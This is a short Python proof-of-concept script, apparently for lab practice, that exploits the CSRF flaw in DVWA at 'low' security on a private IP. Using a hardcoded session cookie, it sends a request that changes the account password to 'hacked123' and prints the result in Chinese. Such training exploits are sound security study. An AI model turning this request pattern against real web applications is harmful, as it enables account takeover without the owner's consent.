import requests

BASE = "http://192.168.73.135/DVWA"
COOKIES = {"PHPSESSID": "5r3df5iqose2umgtou7uo43lu0", "security": "low"}
NEW_PASS = "hacked123"


def verify_csrf():
    url = f"{BASE}/vulnerabilities/csrf/"
    params = {
        "password_new": NEW_PASS,
        "password_conf": NEW_PASS,
        "Change": "Change"
    }
    try:
        r = requests.get(url, params=params, cookies=COOKIES, timeout=5)
        r.raise_for_status()
    except requests.exceptions.RequestException as e:
        print(f"[-],请求异常：{e}")
        return
    if "Password Changed" in r.text:
        print(f"[+]漏洞存在！密码已改为：{NEW_PASS}")
    else:
        print("[-]未成功！检查 Cookie 或 security等级")


if __name__ == "__main__":
    verify_csrf()
